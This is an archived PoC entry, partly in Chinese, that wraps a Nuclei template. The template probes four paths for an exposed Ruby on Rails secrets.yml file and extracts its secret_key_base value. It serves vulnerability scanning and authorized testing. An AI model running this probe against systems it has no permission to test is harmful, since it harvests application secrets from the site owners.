---
title: 'ruby-secrets-file: Ruby on Rails secrets.yml File Exposure'
cve: ''
severity: 高危
type: ''
vendor: rubyonrails
product: Ruby on Rails
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/secrets-file.yaml
biupoc_url: https://poc.biu.life/ti/D5ckgPre2fAV7BMihfSl_KfjQ6zu0KZ_6Leg4zyu079OjIOImN0uqAE5b8rQiYSrsanGurI-oOsc0aDDSGncnYDrxECKK1fIvWk
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://www.daehee.com/blog/decrypt-ruby-on-rails-credentials/
- https://stackoverflow.com/questions/44872650/rails-security-risk-of-adding-secrets-yml-to-git
- https://medium.com/kadwill/what-is-the-secrets-yml-file-in-rails-db52db05ed9d
- https://www.sitepoint.com/anatomy-of-an-exploit-an-in-depth-look-at-the-rails-yaml-vulnerability/
---

# ruby-secrets-file: Ruby on Rails secrets.yml File Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D5ckgPre2fAV7BMihfSl_KfjQ6zu0KZ_6Leg4zyu079OjIOImN0uqAE5b8rQiYSrsanGurI-oOsc0aDDSGncnYDrxECKK1fIvWk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruby on Rails
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruby on Rails internal secret file is exposed.

## PoC

```yaml
id: ruby-secrets-file

info:
  name: Ruby on Rails secrets.yml File Exposure
  author: DhiyaneshDK
  severity: high
  description: Ruby on Rails internal secret file is exposed.
  reference:
    - https://www.exploit-db.com/ghdb/6283
  classification:
    cpe: cpe:2.3:a:rubyonrails:rails:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 4
    vendor: rubyonrails
    product: rails
    google-query: intitle:"index of" "secrets.yml"
  tags: cloud,devops,files,exposure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/secrets.yml"
      - "{{BaseURL}}/config/secrets.yml"
      - "{{BaseURL}}/test/config/secrets.yml"
      - "{{BaseURL}}/redmine/config/secrets.yml"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - 'secret_key_base: ([a-z0-9]+)'

      - type: word
        part: header
        words:
          - "application/json"
          - "text/html"
        negative: true
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - 'secret_key_base: ([a-z0-9]+)'
# digest: 4a0a00473045022100d31920a1da2768b3532b344331e91fe4bf596ec3d30a75499eaa7665ed12d98202200d5d19ea4cb4d099269eb468644fcbf5816e9d51e1255c9f4ff6ccf5eec2a0e1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruby-secrets-file-ruby-on-rails-secrets-yml-file-exposure.yaml`](../../pocs/2025/2025_ruby-secrets-file-ruby-on-rails-secrets-yml-file-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/secrets-file.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates
- https://www.daehee.com/blog/decrypt-ruby-on-rails-credentials/
- https://stackoverflow.com/questions/44872650/rails-security-risk-of-adding-secrets-yml-to-git
- https://medium.com/kadwill/what-is-the-secrets-yml-file-in-rails-db52db05ed9d
- https://www.sitepoint.com/anatomy-of-an-exploit-an-in-depth-look-at-the-rails-yaml-vulnerability/
